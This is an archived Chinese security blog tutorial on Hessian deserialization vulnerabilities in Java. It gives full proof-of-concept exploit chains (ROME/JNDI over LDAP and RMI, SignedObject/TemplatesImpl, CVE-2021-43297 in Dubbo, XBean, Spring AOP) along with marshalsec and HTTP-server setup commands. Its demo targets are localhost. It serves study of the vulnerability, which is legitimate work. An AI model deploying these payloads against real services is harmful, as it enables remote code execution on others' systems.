---
title: Hessian反序列化
author: Infernity
blog_name: Infernity's Blog
blog_url: https://infernity.top/
source_url: https://infernity.top/2025/03/03/Hessian%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96
published_at: '2025-03-03'
archived_at: '2026-12-28'
category: 01-web-security
tags:
- JAVA
summary: Hessian是一个基于RPC的高性能二进制远程传输协议，官方对Java、Flash/Flex、Python、C++、.NET C#等多种语言都进行了实现，并且Hessian一般通过Web Service提供服务。在Java中，Hessian的使用方法非常简单，它使用Java语言接口定义了远程对象，并通过序列化和反序列...
license: 版权归原作者所有
content_hash: sha256:cd331154d886de83e6e99cabd861e1a1ba4c0ada220c949285f67206389e175b
---

> **原文标题**：Hessian反序列化
> **作者 / 博客**：Infernity（[Infernity's Blog](https://infernity.top/)）
> **原文链接**：<https://infernity.top/2025/03/03/Hessian%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96>
> **发布日期**：2025-03-03 ｜ **归档日期**：2026-12-28
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

Hessian是一个基于RPC的高性能二进制远程传输协议，官方对Java、Flash/Flex、Python、C++、.NET C#等多种语言都进行了实现，并且Hessian一般通过Web Service提供服务。在Java中，Hessian的使用方法非常简单，它使用Java语言接口定义了远程对象，并通过序列化和反序列化将对象转为Hessian二进制格式进行传输。

## 环境配置：

jdk 8u66

```xml
<dependencies>
    <dependency>
        <groupId>com.caucho</groupId>
        <artifactId>hessian</artifactId>
        <version>4.0.63</version>
    </dependency>
    <dependency>
        <groupId>rome</groupId>
        <artifactId>rome</artifactId>
        <version>1.0</version>
    </dependency>
    <dependency>
        <groupId>org.javassist</groupId>
        <artifactId>javassist</artifactId>
        <version>3.25.0-GA</version>
    </dependency>
</dependencies>
```

## 简单使用Hessian进行序列化与反序列化

Person类

```java
import java.io.Serializable;

public class Person implements Serializable {
    public String name;
    public int age;

    public int getAge() {
        return age;
    }

    public String getName() {
        return name;
    }

    public void setAge(int age) {
        this.age = age;
    }

    public void setName(String name) {
        this.name = name;
    }
}
```

测试类

```java
import com.caucho.hessian.io.Hessian2Input;
import com.caucho.hessian.io.Hessian2Output;

import java.io.ByteArrayInputStream;
import java.io.ByteArrayOutputStream;
import java.io.IOException;
import java.io.Serializable;

public class Main implements Serializable {
    public static void main(String[] args) throws Exception {
        Person p = new Person();
        p.setAge(20);
        p.setName("Infernity");
        byte[] b = Hessian2_serialize(p);
        System.out.println(new String(b));
        System.out.println(Hessian2_unserialize(b));
    }

    //hessian2依赖的序列化
    public static byte[] Hessian2_serialize(Object o) throws IOException {
        ByteArrayOutputStream baos = new ByteArrayOutputStream();
        Hessian2Output hessian2Output = new Hessian2Output(baos);
        hessian2Output.writeObject(o);
        hessian2Output.flush();
        return baos.toByteArray();
    }

    //hessian2依赖的反序列化
    public static Object Hessian2_unserialize(byte[] bytes) throws IOException {
        ByteArrayInputStream bais = new ByteArrayInputStream(bytes);
        Hessian2Input hessian2Input = new Hessian2Input(bais);
        Object o = hessian2Input.readObject();
        return o;
    }
}
```

## 反序列化链子分析

Hessian反序列化漏洞的关键出在`HessianInput::readObject`方法上

![HessianInput_readObject](./images/01.webp)

可以看到该方法读取了序列化结果的第一个byte，而由于Hessian会将序列化的结果处理成一个**Map**，所以序列化结果的第一个byte**总为M（ASCII为77）**

![2](./images/02.webp)

![3](./images/03.webp)

![4](./images/04.webp)

值得注意的是，把serialize和unserialize都换成hessian2的依赖，虽然第一个字节不是77了，但是依然能进到`SerializerFactory::readMap`方法，跟进readMap方法。

![SerializerFactory_readMap](./images/05.webp)

通过getDeserializer()来获取一个deserializer，跟进`getDeserializer`方法

![getDeserializer](./images/06.webp)

在生成deserializer后，java会创建一个HashMap作为缓存，并将我们需要反序列化的对象作为key放入HashMap中。对，使用了`HashMap.put`方法，也就是说这里可以调任意类的`hashCode`方法。

那就可以直接结合ROME原生链来打JDNI反序列化了。

### LDAP打法：

#### 1、写好一个要注册的Exploit：

```java
import javax.naming.Context;
import javax.naming.Name;
import javax.naming.spi.ObjectFactory;
import java.io.IOException;
import java.io.Serializable;
import java.util.Hashtable;

public class Exploit implements ObjectFactory, Serializable {
    public Exploit() {
        try {
            Runtime.getRuntime().exec("calc");
        } catch (IOException e) {
            e.printStackTrace();
        }
    }

    @Override
    public Object getObjectInstance(Object obj, Name name, Context nameCtx, Hashtable<?, ?> environment) throws Exception {
        return null;
    }

    public static void main(String[] args) {
        Exploit exploit = new Exploit();
    }
}
```

然后把这个类构建成`.class`文件，在构建目录运行：

```bash
python3 -m http.server 8000
```

开启一个web目录访问服务。

#### 2、利用marshalsec开启一个LDAPRefServer

工具下载地址：<https://github.com/RandomRobbieBF/marshalsec-jar>

使用jdk8，运行：

```bash
java -cp marshalsec-0.0.3-SNAPSHOT-all.jar marshalsec.jndi.LDAPRefServer http://127.0.0.1:8000/#Exploit 1389
```

#### 3、运行poc

```java
import com.caucho.hessian.io.HessianInput;
import com.caucho.hessian.io.HessianOutput;
import com.sun.rowset.JdbcRowSetImpl;
import com.sun.syndication.feed.impl.EqualsBean;
import com.sun.syndication.feed.impl.ToStringBean;

import java.io.ByteArrayInputStream;
import java.io.ByteArrayOutputStream;
import java.io.IOException;
import java.io.Serializable;
import java.lang.reflect.Array;
import java.lang.reflect.Constructor;
import java.lang.reflect.Field;
import java.util.HashMap;

public class Main implements Serializable {
    public static void main(String[] args) throws Exception {
        JdbcRowSetImpl jdbcRowSet = new JdbcRowSetImpl();
        String url = "ldap://127.0.0.1:1389/Exploit";
        jdbcRowSet.setDataSourceName(url);

        ToStringBean toStringBean = new ToStringBean(JdbcRowSetImpl.class,jdbcRowSet);
        EqualsBean equalsBean = new EqualsBean(ToStringBean.class,toStringBean);
        //手动生成HashMap，防止提前调用hashcode()
        HashMap hashMap = makeMap(equalsBean,"114514");

        byte[] s = Hessian_serialize(hashMap);
        Hessian_unserialize(s);
    }

    //hessian依赖的序列化
    public static byte[] Hessian_serialize(Object o) throws IOException {
        ByteArrayOutputStream baos = new ByteArrayOutputStream();
        HessianOutput hessianOutput = new HessianOutput(baos);
        hessianOutput.writeObject(o);
        hessianOutput.flush();
        return baos.toByteArray();
    }

    //hessian依赖的反序列化
    public static Object Hessian_unserialize(byte[] bytes) throws IOException {
        ByteArrayInputStream bais = new ByteArrayInputStream(bytes);
        HessianInput hessianInput = new HessianInput(bais);
        Object o = hessianInput.readObject();
        return o;
    }

    public static void setValue(Object obj, String name, Object value) throws Exception{
        Field field = obj.getClass().getDeclaredField(name);
        field.setAccessible(true);
        field.set(obj, value);
    }

    public static HashMap<Object, Object> makeMap ( Object v1, Object v2 ) throws Exception {
        HashMap<Object, Object> s = new HashMap<>();
        setValue(s, "size", 2);
        Class<?> nodeC;
        try {
            nodeC = Class.forName("java.util.HashMap$Node");
        }
        catch ( ClassNotFoundException e ) {
            nodeC = Class.forName("java.util.HashMap$Entry");
        }
        Constructor<?> nodeCons = nodeC.getDeclaredConstructor(int.class, Object.class, Object.class, nodeC);
        nodeCons.setAccessible(true);

        Object tbl = Array.newInstance(nodeC, 2);
        Array.set(tbl, 0, nodeCons.newInstance(0, v1, v1, null));
        Array.set(tbl, 1, nodeCons.newInstance(0, v2, v2, null));
        setValue(s, "table", tbl);
        return s;
    }
}
```

![ldap](./images/07.webp)

### RMI打法：

第一步跟上面的一样。

#### 2、写一个RMIServer并运行

```java
import com.sun.jndi.rmi.registry.ReferenceWrapper;

import javax.naming.NamingException;
import javax.naming.Reference;
import java.rmi.AlreadyBoundException;
import java.rmi.RemoteException;
import java.rmi.registry.LocateRegistry;
import java.rmi.registry.Registry;

public class RMIServer {
    public static void main(String[] args) throws RemoteException, NamingException, AlreadyBoundException {
        Registry registry = LocateRegistry.createRegistry(1099);
        System.out.println("Java RMI registry created. port on 1099");
        Reference reference = new Reference("Exploit", "Exploit", "http://127.0.0.1:8000/");
        ReferenceWrapper referenceWrapper = new ReferenceWrapper(reference);
        registry.bind("Exploit", referenceWrapper);
    }
}
```

#### 3、把刚刚poc里的url改成“rmi://127.0.0.1:1099/Exploit”并运行

![rmi](./images/08.webp)

## Hessian2+SignedObject二次反序列化

JNDI需要出网才能利用，所以通常被认为限制很高，因此还需要找无需出网的利用方式。或许你还记得ROME中的TemplatesImpl利用链，其能够加载任意类，进而任意代码执行，下面我们来尝试构造。

```java
public static void main(String[] args) throws Exception {
    byte[] bytes = ClassPool.getDefault().get(calc.class.getName()).toBytecode();
    TemplatesImpl templates = (TemplatesImpl) getTemplates(bytes);

    ToStringBean toStringBean = new ToStringBean(Templates.class,templates);
    EqualsBean equalsBean = new EqualsBean(ToStringBean.class,toStringBean);
    //手动生成HashMap，防止提前调用hashcode()
    HashMap hashMap = makeMap(equalsBean,"114514");

    byte[] s = Hessian2_serialize(hashMap);
    Hessian2_unserialize(s);
}
```

运行发现并没有弹计算器，这里其实是由于TemplatesImpl类中被`transient`修饰的`_tfactory`属性无法被序列化的（这也是这个修饰符本来的作用），进而导致TemplatesImpl类无法初始化。

![transient](./images/09.webp)

### 那为什么之前用java原生反序列化不会出现这个问题呢？

在使用Java原生的反序列化时，如果被反序列化的类重写了`readObject()`，那么Java就会通过反射来调用重写的`readObject()`

![5](./images/10.webp)

来看看`TemplatesImpl::readObject()`

![TemplatesImpl_readObject](./images/11.webp)

可以看到这里手动new了一个`TransformerFactoryImpl`类赋值给`_tfactory`，这样就解决了`_tfactory`无法被序列化的情况。

### 构造二次反序列化

既然我们无法通过`Hessian2Input.readObject()`来反序列化TemplatesImpl类，那么我们能不能找到一个能够反序列化任意类的类呢？

其中一个常见的方式是使用`java.security.SignedObject`进行二次反序列化。SignedObject类的构造函数能够序列化一个类并且将其存储到属性content中。

![SignedObject](./images/12.webp)

在其`getObject`方法中能够将其反序列化出来，并且该方法还是`getter`，可以被ROME链调用，简直完美。

![getObject](./images/13.webp)

### poc

```java
import com.caucho.hessian.io.Hessian2Input;
import com.caucho.hessian.io.Hessian2Output;
import com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl;
import com.sun.org.apache.xalan.internal.xsltc.trax.TransformerFactoryImpl;
import com.sun.syndication.feed.impl.EqualsBean;
import com.sun.syndication.feed.impl.ToStringBean;
import javassist.ClassPool;

import javax.management.BadAttributeValueExpException;
import javax.xml.transform.Templates;
import java.io.ByteArrayInputStream;
import java.io.ByteArrayOutputStream;
import java.io.IOException;
import java.io.Serializable;
import java.lang.reflect.Array;
import java.lang.reflect.Constructor;
import java.lang.reflect.Field;
import java.security.*;
import java.util.HashMap;

public class Main implements Serializable {
    public static void main(String[] args) throws Exception {
        byte[] bytes = ClassPool.getDefault().get(calc.class.getName()).toBytecode();
        TemplatesImpl templates = (TemplatesImpl) getTemplates(bytes);

        ToStringBean toStringBean = new ToStringBean(Templates.class,templates);
        EqualsBean equalsBean = new EqualsBean(ToStringBean.class,toStringBean);
        //手动生成HashMap，防止提前调用hashcode()
        HashMap hashMap = makeMap(equalsBean,"114514");

        //二次反序列化
        SignedObject signedObject = second_serialize(hashMap);

        ToStringBean toStringBean2 = new ToStringBean(SignedObject.class,signedObject);
        EqualsBean equalsBean2 = new EqualsBean(ToStringBean.class,toStringBean2);
        HashMap hashMap2 = makeMap(equalsBean2,"114514");

        byte[] s = Hessian2_serialize(hashMap2);
        Hessian2_unserialize(s);
    }

    public static SignedObject second_serialize(Object o) throws NoSuchAlgorithmException, IOException, SignatureException, InvalidKeyException {
        KeyPairGenerator kpg = KeyPairGenerator.getInstance("DSA");
        kpg.initialize(1024);
        KeyPair kp = kpg.generateKeyPair();
        SignedObject signedObject = new SignedObject((Serializable) o, kp.getPrivate(), Signature.getInstance("DSA"));
        return signedObject;
    }

    public static Object getTemplates(byte[] bytes) throws Exception {
        Templates templates = new TemplatesImpl();
        setValue(templates, "_bytecodes", new byte[][]{bytes});
        setValue(templates, "_name", "Infernity");
        setValue(templates, "_tfactory", new TransformerFactoryImpl());
        return templates;
    }

    //hessian依赖的序列化
    public static byte[] Hessian2_serialize(Object o) throws IOException {
        ByteArrayOutputStream baos = new ByteArrayOutputStream();
        Hessian2Output hessian2Output = new Hessian2Output(baos);
        hessian2Output.writeObject(o);
        hessian2Output.flush();
        return baos.toByteArray();
    }

    //hessian依赖的反序列化
    public static Object Hessian2_unserialize(byte[] bytes) throws IOException {
        ByteArrayInputStream bais = new ByteArrayInputStream(bytes);
        Hessian2Input hessian2Input = new Hessian2Input(bais);
        Object o = hessian2Input.readObject();
        return o;
    }

    public static void setValue(Object obj, String name, Object value) throws Exception{
        Field field = obj.getClass().getDeclaredField(name);
        field.setAccessible(true);
        field.set(obj, value);
    }

    public static HashMap<Object, Object> makeMap ( Object v1, Object v2 ) throws Exception {
        HashMap<Object, Object> s = new HashMap<>();
        setValue(s, "size", 2);
        Class<?> nodeC;
        try {
            nodeC = Class.forName("java.util.HashMap$Node");
        }
        catch ( ClassNotFoundException e ) {
            nodeC = Class.forName("java.util.HashMap$Entry");
        }
        Constructor<?> nodeCons = nodeC.getDeclaredConstructor(int.class, Object.class, Object.class, nodeC);
        nodeCons.setAccessible(true);

        Object tbl = Array.newInstance(nodeC, 2);
        Array.set(tbl, 0, nodeCons.newInstance(0, v1, v1, null));
        Array.set(tbl, 1, nodeCons.newInstance(0, v2, v2, null));
        setValue(s, "table", tbl);
        return s;
    }
}
```

![6](./images/14.webp)

## Apache Dubbo Hessian2异常处理反序列化漏洞（CVE-2021-43297）

字符串和对象拼接导致隐式触发了该对象的`toString`方法, 从而引发后续一系列的利用方式。

问题主要出在`Hessian2Input::expect`方法：

![Hessian2Input_expect](./images/15.webp)

我们看看哪里调用了expect方法：

![7](./images/16.webp)

有很多，随便找一个，我这里以`readString`方法举例。

![readString](./images/17.webp)

只要tag的值不满足以上所有的case情况，那么就会进入expect函数。

再来看看哪里调用了`readString`方法，在`readObjectDefinition`方法中。

![readObjectDefinition](./images/18.webp)

而在`Hessian2Input::readObject`方法中读取tag，当tag为“C”也就是67的时候就会调用`readObjectDefinition`方法。

![readObject](./images/19.webp)

所以，我们要让tag为67（C的ASCII码），可以给序列化得到的bytes数组前加一个67

### poc

```java
import com.caucho.hessian.io.Hessian2Input;
import com.caucho.hessian.io.Hessian2Output;
import com.sun.rowset.JdbcRowSetImpl;
import com.sun.syndication.feed.impl.ToStringBean;

import java.io.ByteArrayInputStream;
import java.io.ByteArrayOutputStream;
import java.io.IOException;
import java.io.Serializable;

public class Main implements Serializable {
    public static void main(String[] args) throws Exception {
        JdbcRowSetImpl jdbcRowSet = new JdbcRowSetImpl();
        String url = "ldap://127.0.0.1:1389/Exploit";
        jdbcRowSet.setDataSourceName(url);

        ToStringBean toStringBean = new ToStringBean(JdbcRowSetImpl.class,jdbcRowSet);   //只留下toString利用点

        byte[] payload = Hessian2_serialize(toStringBean);
        byte[] re_payload = new byte[payload.length + 1];
        System.arraycopy(new byte[]{67}, 0, re_payload, 0, 1);   //第一个byte为67
        System.arraycopy(payload, 0, re_payload, 1, payload.length);    //后面的内容是正常payload

        Hessian2_unserialize(re_payload);
    }

    //hessian依赖的序列化
    public static byte[] Hessian2_serialize(Object o) throws IOException {
        ByteArrayOutputStream baos = new ByteArrayOutputStream();
        Hessian2Output hessian2Output = new Hessian2Output(baos);
        hessian2Output.writeObject(o);
        hessian2Output.flush();
        return baos.toByteArray();
    }

    //hessian依赖的反序列化
    public static Object Hessian2_unserialize(byte[] bytes) throws IOException {
        ByteArrayInputStream bais = new ByteArrayInputStream(bytes);
        Hessian2Input hessian2Input = new Hessian2Input(bais);
        Object o = hessian2Input.readObject();
        return o;
    }
}
```

![toString](./images/20.webp)

## XBean链

### 依赖

```xml
<dependency>
  <groupId>org.apache.xbean</groupId>
  <artifactId>xbean-naming</artifactId>
  <version>4.5</version>
</dependency>
```

### 链子寻找

我们还是先利用XString来触发任意toString，来看到`ContextUtil.ReadOnlyBinding`类的`toString`方法，

ReadOnlyBinding类继承了`Binding`类，它没有重写toString方法，所以来看到Binding类的toString方法。

![XBeantoString](./images/21.webp)

可以看到调用了`ReadOnlyBinding.getObject`方法，跟进。

![ReadOnlyBinding_getObject](./images/22.webp)

我们跟进静态resolve方法。

![resolve](./images/23.webp)

可以看到该方法调用 NamingManager的`getObjectInstance`方法，后续触发的逻辑就跟[Resin反序列化](https://infernity.top/2025/03/02/Resin%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96/)的后面一致了，从远程加载恶意类字节码。

### poc

```java
import com.caucho.hessian.io.Hessian2Input;
import com.caucho.hessian.io.Hessian2Output;
import com.sun.org.apache.xpath.internal.objects.XString;
import org.apache.xbean.naming.context.ContextUtil;
import org.apache.xbean.naming.context.WritableContext;

import javax.naming.Context;
import javax.naming.Reference;
import java.io.ByteArrayInputStream;
import java.io.ByteArrayOutputStream;
import java.io.IOException;
import java.lang.reflect.Array;
import java.lang.reflect.Constructor;
import java.lang.reflect.Field;
import java.util.HashMap;

public class Main {
    public static void main(String[] args) throws Exception {
        Reference refObj = new Reference("Exploit","Exploit","http://localhost:8000/");

        Context context = new WritableContext(); //随便获取一个public的context对象
        ContextUtil.ReadOnlyBinding rob = new ContextUtil.ReadOnlyBinding("Infernity",refObj,context);
        XString xString = new XString("Infernity");

        Object obj = HashMap_to_anyequals_to_anytoString(xString,rob);

        byte[] payload = Hessian2_serialize(obj);
        Hessian2_unserialize(payload);
    }

    public static Object HashMap_to_anyequals_to_anytoString(Object anyobj_equals,Object anyobj_toString) throws Exception{
        HashMap hashMap1 = new HashMap();
        HashMap hashMap2 = new HashMap();
        // 这里的顺序很重要，不然在调用equals方法时可能调用的是JSONArray.equals(XString)
        hashMap1.put("yy", anyobj_toString);
        hashMap1.put("zZ", anyobj_equals);
        hashMap2.put("yy", anyobj_equals);
        hashMap2.put("zZ", anyobj_toString);

        HashMap map = makeMap(hashMap1, hashMap2);
        return map;
    }

    //hashmap的put实际上就是，防止提前调用hashcode()
    public static HashMap<Object, Object> makeMap (Object v1, Object v2 ) throws Exception {
        HashMap<Object, Object> map = new HashMap<>();
        // 这里是在通过反射添加map的元素，而非put添加元素，因为put添加元素会导致在put的时候就会触发RCE，
        // 一方面会导致报错异常退出，代码走不到序列化那里；另一方面如果是命令执行是反弹shell，还可能会导致反弹的是自己的shell而非受害者的shell
        setValue(map, "size", 2); //设置size为2，就代表着有两组
        Class<?> nodeC;
        try {
            nodeC = Class.forName("java.util.HashMap$Node");
        }
        catch ( ClassNotFoundException e ) {
            nodeC = Class.forName("java.util.HashMap$Entry");
        }
        Constructor<?> nodeCons = nodeC.getDeclaredConstructor(int.class, Object.class, Object.class, nodeC);
        nodeCons.setAccessible(true);

        Object tbl = Array.newInstance(nodeC, 2);
        Array.set(tbl, 0, nodeCons.newInstance(0, v1, v1, null));
        Array.set(tbl, 1, nodeCons.newInstance(0, v2, v2, null));
        setValue(map, "table", tbl);
        return map;
    }

    //反射改值
    public static void setValue(Object obj, String name, Object value) throws Exception{
        Field field = obj.getClass().getDeclaredField(name);
        field.setAccessible(true);
        field.set(obj, value);
    }

    //hessian依赖的序列化
    public static byte[] Hessian2_serialize(Object o) throws IOException {
        ByteArrayOutputStream baos = new ByteArrayOutputStream();
        Hessian2Output hessian2Output = new Hessian2Output(baos);
        hessian2Output.getSerializerFactory().setAllowNonSerializable(true);
        hessian2Output.writeObject(o);
        hessian2Output.flush();
        return baos.toByteArray();
    }

    //hessian依赖的反序列化
    public static Object Hessian2_unserialize(byte[] bytes) throws IOException {
        ByteArrayInputStream bais = new ByteArrayInputStream(bytes);
        Hessian2Input hessian2Input = new Hessian2Input(bais);
        Object o = hessian2Input.readObject();
        return o;
    }
}
```

![8](./images/24.webp)

## Spring AOP链

### 依赖

```xml
<dependency>
  <groupId>org.springframework</groupId>
  <artifactId>spring-aop</artifactId>
  <version>5.0.0.RELEASE</version>
</dependency>
<dependency>
  <groupId>org.springframework</groupId>
  <artifactId>spring-context</artifactId>
  <version>4.1.3.RELEASE</version>
</dependency>
<dependency>
  <groupId>org.aspectj</groupId>
  <artifactId>aspectjweaver</artifactId>
  <version>1.6.10</version>
</dependency>
```

### 链子寻找I

这条链的触发点在于 AspectJAwareAdvisorAutoProxyCreator$PartiallyComparableAdvisorHolder类的 `toString` 方法，调用 `advisor`对象的 `getOrder` 方法。

![PartiallyComparableAdvisorHolder_toString](./images/25.webp)

此时就需要找同时实现了 `Advisor` 和 `Ordered` 接口的类，于是找到了 AspectJPointcutAdvisor 类。

![getOrder](./images/26.webp)

这个类的 `getOrder` 方法调用 AbstractAspectJAdvice 类的 `getOrder` 方法。

![getObject2](./images/27.webp)

继续跟进，

![getObject3](./images/28.webp)

又调用了`AspectInstanceFactory`类的getOrder方法。

继续找 AspectInstanceFactory 的子类看有没有可以触发的点，找到了 `BeanFactoryAspectInstanceFactory`，其 `getOrder` 方法调用 beanFactory 的 `getType` 方法。

![getObject4](./images/29.webp)

继续找有什么类继承了BeanFactory接口，并且有`getType`方法可以被利用的。

在SimpleJndiBeanFactory 类的`getType`方法中，我们一直跟进：

![getType](./images/30.webp)

![doGetType](./images/31.webp)

![doGetSingleton](./images/32.webp)

他的的 `doGetType` 方法调用 `doGetSingleton` 方法执行 JNDI 查询，组成了完整的利用链。

#### 注意

1、在最后的SimpleJndiBeanFactory类的doGetType方法中，我们需要进入if，这里有一个`isSingleton`方法判断，进去看看。

![9](./images/33.webp)

![10](./images/34.webp)

![11](./images/35.webp)

这里判断`shareableResources`属性中是否包含我们传入的URL字符串，所以获取到SimpleJndiBeanFactory对象后，需要调用其`setShareableResources`方法，把恶意url添加进`shareableResources`属性。

```java
SimpleJndiBeanFactory beanFactory = new SimpleJndiBeanFactory();
beanFactory.setShareableResources(url);
```

2、AspectJPointcutAdvisor类的构造方法是公有的，我本来准备直接通过new来获取AspectJPointcutAdvisor对象，但是下面的`advice.buildSafePointcut`方法会报错，所以这里还是老老实实通过createWithoutConstructor来构造吧。

![AspectJPointcutAdvisor](./images/36.webp)

3、马的这链子类名都长得差不多，看的我晕头转向的。

#### poc

```java
import com.caucho.hessian.io.Hessian2Input;
import com.caucho.hessian.io.Hessian2Output;
import com.sun.org.apache.xpath.internal.objects.XString;
import org.apache.commons.logging.impl.NoOpLog;
import org.springframework.aop.aspectj.AbstractAspectJAdvice;
import org.springframework.aop.aspectj.AspectInstanceFactory;
import org.springframework.aop.aspectj.AspectJAroundAdvice;
import org.springframework.aop.aspectj.AspectJPointcutAdvisor;
import org.springframework.aop.aspectj.annotation.BeanFactoryAspectInstanceFactory;
import org.springframework.jndi.support.SimpleJndiBeanFactory;
import sun.reflect.ReflectionFactory;

import java.io.ByteArrayInputStream;
import java.io.ByteArrayOutputStream;
import java.io.IOException;
import java.lang.reflect.*;
import java.util.HashMap;

public class Main {
    public static void main(String[] args) throws Exception {
        String url = "ldap://127.0.0.1:1389/Exploit";

        //获取SimpleJndiBeanFactory对象
        SimpleJndiBeanFactory beanFactory = new SimpleJndiBeanFactory();
        beanFactory.setShareableResources(url);  //修改属性，满足if的需要

        //获取BeanFactoryAspectInstanceFactory的对象,把beanFactory属性赋值为beanFactory对象,把name属性赋值为refObj
        AspectInstanceFactory instanceFactory = createWithoutConstructor(BeanFactoryAspectInstanceFactory.class);
        setFieldValue(instanceFactory, "beanFactory", beanFactory);
        setFieldValue(instanceFactory, "name", url);

        //AbstractAspectJAdvice是抽象类，AspectJAroundAdvice继承了这个类，可以获取它的对象。
        //获取AspectJAroundAdvice的对象,把aspectInstanceFactory属性赋值为AspectInstanceFactory对象
        AbstractAspectJAdvice advice = createWithoutConstructor(AspectJAroundAdvice.class);
        setFieldValue(advice,"aspectInstanceFactory",instanceFactory);

        //获取AspectJPointcutAdvisor的对象,把advice属性赋值为AbstractAspectJAdvice对象
        AspectJPointcutAdvisor advisor = createWithoutConstructor(AspectJPointcutAdvisor.class);
        setFieldValue(advisor,"advice",advice);

        //获取PartiallyComparableAdvisorHolder的对象,把advisor属性赋值为AspectJPointcutAdvisor的对象
        Class<?> PCAH = Class.forName("org.springframework.aop.aspectj.autoproxy.AspectJAwareAdvisorAutoProxyCreator$PartiallyComparableAdvisorHolder");   //类中的类用$
        Object pcah = createWithoutConstructor(PCAH);
        setFieldValue(pcah,"advisor",advisor);

        Object obj = HashMap_to_anyequals_to_anytoString(new XString("Infernity"),pcah);

        byte[] payload = Hessian2_serialize(obj);
        Hessian2_unserialize(payload);
    }

    //设置已实例化类中的值
    public static void setFieldValue ( final Object obj, final String fieldName, final Object value ) throws Exception {
        final Field field = getField(obj.getClass(), fieldName);
        field.set(obj, value);
    }

    public static Field getField ( final Class<?> clazz, final String fieldName ) throws Exception {
        try {
            Field field = clazz.getDeclaredField(fieldName);
            if (field != null)
                field.setAccessible(true);
            else if (clazz.getSuperclass() != null)
                field = getField(clazz.getSuperclass(), fieldName);

            return field;
        } catch (NoSuchFieldException e) {
            if (!clazz.getSuperclass().equals(Object.class)) {
                return getField(clazz.getSuperclass(), fieldName);
            }
            throw e;
        }
    }

    public static <T> T createWithoutConstructor(Class<T> classToInstantiate) throws NoSuchMethodException, InstantiationException, IllegalAccessException, InvocationTargetException {
        return createWithConstructor(classToInstantiate, Object.class, new Class[0], new Object[0]);
    }

    public static <T> T createWithConstructor(Class<T> classToInstantiate, Class<? super T> constructorClass, Class<?>[] consArgTypes, Object[] consArgs) throws NoSuchMethodException, InstantiationException, IllegalAccessException, InvocationTargetException, InvocationTargetException {
        Constructor<? super T> objCons = constructorClass.getDeclaredConstructor(consArgTypes);
        objCons.setAccessible(true);
        Constructor<?> sc = ReflectionFactory.getReflectionFactory().newConstructorForSerialization(classToInstantiate, objCons);
        sc.setAccessible(true);
        return (T) sc.newInstance(consArgs);
    }

    public static Object HashMap_to_anyequals_to_anytoString(Object anyobj_equals,Object anyobj_toString) throws Exception{
        HashMap hashMap1 = new HashMap();
        HashMap hashMap2 = new HashMap();
        // 这里的顺序很重要，不然在调用equals方法时可能调用的是JSONArray.equals(XString)
        hashMap1.put("yy", anyobj_toString);
        hashMap1.put("zZ", anyobj_equals);
        hashMap2.put("yy", anyobj_equals);
        hashMap2.put("zZ", anyobj_toString);

        HashMap map = makeMap(hashMap1, hashMap2);
        return map;
    }

    //hashmap的put实际上就是，防止提前调用hashcode()
    public static HashMap<Object, Object> makeMap (Object v1, Object v2 ) throws Exception {
        HashMap<Object, Object> map = new HashMap<>();
        // 这里是在通过反射添加map的元素，而非put添加元素，因为put添加元素会导致在put的时候就会触发RCE，
        // 一方面会导致报错异常退出，代码走不到序列化那里；另一方面如果是命令执行是反弹shell，还可能会导致反弹的是自己的shell而非受害者的shell
        setValue(map, "size", 2); //设置size为2，就代表着有两组
        Class<?> nodeC;
        try {
            nodeC = Class.forName("java.util.HashMap$Node");
        }
        catch ( ClassNotFoundException e ) {
            nodeC = Class.forName("java.util.HashMap$Entry");
        }
        Constructor<?> nodeCons = nodeC.getDeclaredConstructor(int.class, Object.class, Object.class, nodeC);
        nodeCons.setAccessible(true);

        Object tbl = Array.newInstance(nodeC, 2);
        Array.set(tbl, 0, nodeCons.newInstance(0, v1, v1, null));
        Array.set(tbl, 1, nodeCons.newInstance(0, v2, v2, null));
        setValue(map, "table", tbl);
        return map;
    }

    //反射改值
    public static void setValue(Object obj, String name, Object value) throws Exception{
        Field field = obj.getClass().getDeclaredField(name);
        field.setAccessible(true);
        field.set(obj, value);
    }

    //hessian依赖的序列化
    public static byte[] Hessian2_serialize(Object o) throws IOException {
        ByteArrayOutputStream baos = new ByteArrayOutputStream();
        Hessian2Output hessian2Output = new Hessian2Output(baos);
        hessian2Output.getSerializerFactory().setAllowNonSerializable(true);
        hessian2Output.writeObject(o);
        hessian2Output.flush();
        return baos.toByteArray();
    }

    //hessian依赖的反序列化
    public static Object Hessian2_unserialize(byte[] bytes) throws IOException {
        ByteArrayInputStream bais = new ByteArrayInputStream(bytes);
        Hessian2Input hessian2Input = new Hessian2Input(bais);
        Object o = hessian2Input.readObject();
        return o;
    }
}
```

### 链子寻找II

在 marshalsec 封装对象时，使用了 HotSwappableTargetSource 封装类，其 `equals` 方法会调用其 target 的 `equals` 方法。

![HotSwappableTargetSource_equals](./images/37.webp)

所以链子还可以这么写

```java
//Object obj = HashMap_to_anyequals_to_anytoString(new XString("Infernity"),pcah);
HotSwappableTargetSource v1 = new HotSwappableTargetSource(pcah);
HotSwappableTargetSource v2 = new HotSwappableTargetSource(new XString("Infernity"));
HashMap map = makeMap(v1, v2);

byte[] payload = Hessian2_serialize(map);
Hessian2_unserialize(payload);
```

其实并无必要。

### 链子寻找III

我们不用触发`XString.equals`，我们找找有没有其他equals方法可用的。

在AbstractPointcutAdvisor类的`equals`方法：

![AbstractPointcutAdvisor_equals](./images/38.webp)

它本类没有这个方法，但是它的子类AbstractBeanFactoryPointcutAdvisor有：

![AbstractBeanFactoryPointcutAdvisor_getAdvice](./images/39.webp)

这里调用了beanFactory的`getBean`方法，还记得我们之前用的哪个类实现了`beanFactory`接口吗？

是SimpleJndiBeanFactory类，我们看到它的`getBean`方法：

![getBean](./images/40.webp)

这里又进到了`doGetSingleton`方法，后面就跟链子I一样了。

#### 注意

1、`SimpleJndiBeanFactory.getAdvice`方法有一个if

![12](./images/41.webp)

还记得`beanFactory.isSingleton`方法吗？判断adviceBeanName属性中是否包含我们传入的URL字符串，所以获取到beanFactory对象后，需要调用其`setAdviceBeanName`方法，把恶意url添加进adviceBeanName属性。

2、由于AbstractBeanFactoryPointcutAdvisor类是抽象类，不好获取他的对象，我们找它的子类，一共有两个，分别是`DefaultBeanFactoryPointcutAdvisor`和`BeanFactoryCacheOperationSourceAdvisor`。

**我们随便用其中一个就行。**

